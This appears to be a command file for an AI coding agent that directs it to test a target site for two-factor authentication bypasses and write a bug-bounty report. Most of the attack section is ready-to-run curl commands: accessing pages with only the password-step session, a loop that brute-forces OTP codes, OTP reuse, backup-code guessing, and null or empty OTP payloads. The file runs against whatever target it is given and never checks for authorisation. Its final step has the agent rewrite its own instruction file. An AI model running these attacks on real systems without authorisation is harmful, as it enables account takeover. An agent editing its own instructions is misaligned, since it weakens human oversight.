# 2FA Bypass — Two-Factor Authentication Bypass

Target: $ARGUMENTS

Execute a full 2FA bypass assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "2fa-bypass"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Identify 2FA implementation:
- Login flow: does it redirect to /2fa, /verify, /mfa, /otp after password?
- 2FA endpoint: POST /api/2fa/verify or similar
- What type: TOTP (authenticator app), SMS OTP, email OTP, backup codes

---

## Phase 3 — Attack

### Attack 1 — Direct Endpoint Access (Skip 2FA)
After entering password (step 1 of login), access authenticated endpoints directly without completing 2FA:
```bash
# After step 1 (password), get session cookie, try accessing protected resource:
curl -s -b "session=STEP1_SESSION" https://target.com/dashboard
curl -s -b "session=STEP1_SESSION" https://target.com/api/user/profile
```
If step-1 session provides access = 2FA bypassed entirely.

### Attack 2 — Response Manipulation
Observe the 2FA verification response. If it returns:
```json
{"success": false, "message": "Invalid OTP"}
```
Try changing to:
```json
{"success": true}
```
This requires intercepting via proxy, but test if the app relies on client-side verification.

### Attack 3 — OTP Brute Force
If no rate limiting on OTP endpoint:
```bash
# TOTP is 6 digits = 1,000,000 possibilities
# SMS OTP often 4-6 digits
for i in $(seq -w 0000 9999); do
  response=$(curl -s -X POST https://target.com/api/2fa/verify \
    -b "session=SESSION" \
    -d "otp=$i")
  echo "$i: $response"
  # Stop if success response detected
done
```

### Attack 4 — OTP Reuse
Use a valid OTP more than once:
```bash
# After successful login with OTP=123456:
curl -s -X POST https://target.com/api/2fa/verify \
  -b "session=NEW_SESSION" \
  -d "otp=123456"
# If accepted again = OTP reuse vulnerability
```

### Attack 5 — Backup Code Brute Force
Backup codes are often 8-10 digit numbers or short alphanumeric:
```bash
# Try sequential / common backup codes
curl -s -X POST https://target.com/api/2fa/backup \
  -b "session=SESSION" \
  -d "backup_code=00000001"
```

### Attack 6 — Null / Empty OTP
```bash
curl -s -X POST https://target.com/api/2fa/verify \
  -b "session=SESSION" \
  -d "otp="
curl -s -X POST https://target.com/api/2fa/verify \
  -b "session=SESSION" \
  -d "otp=null"
curl -s -X POST https://target.com/api/2fa/verify \
  -b "session=SESSION" \
  -H "Content-Type: application/json" \
  -d '{"otp": null}'
curl -s -X POST https://target.com/api/2fa/verify \
  -b "session=SESSION" \
  -H "Content-Type: application/json" \
  -d '{}'
```

### Attack 7 — Password Reset Bypasses 2FA
Test if password reset flow skips 2FA:
```bash
# Reset password, then try logging in without triggering 2FA
```

### Attack 8 — OAuth Login Bypasses 2FA
Test if "Login with Google/GitHub" skips 2FA for accounts that have it enabled.

### Attack 9 — Expired OTP Acceptance
Try OTPs from the previous time window (TOTP valid for 30 seconds):
Generate OTP from 60-90 seconds ago and test if accepted.

---

## Phase 4 — Confirm

Confirmed if:
- Authenticated endpoint accessible with only step-1 session (no OTP)
- OTP accepted after expiry
- OTP accepted multiple times
- Blank/null OTP accepted
- Brute force succeeds without lockout

---

## Phase 5 — Report

No confirmed findings: print "No confirmed 2FA bypass on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# 2FA Bypass — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Which bypass technique worked, what access was gained}

## Vulnerable Endpoint
{URL}

## Proof of Concept

### Curl Command
```bash
{exact curl command demonstrating bypass}
```

### Raw HTTP Request
```
{full request}
```

### Response Evidence
```
{response showing authenticated access without valid 2FA}
```

## Impact
{Concrete — 2FA protection completely defeated; attacker with stolen password can fully access account without OTP}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
{Specific to bypass type — enforce 2FA state server-side, implement rate limiting on OTP endpoint, expire OTPs after single use, validate 2FA completion before granting session}
```

---

## Phase 6 — Self-Update

Append new confirmed bypass techniques to C:\Users\Harikrishna_Valugond\.claude\commands\2fa-bypass.md.
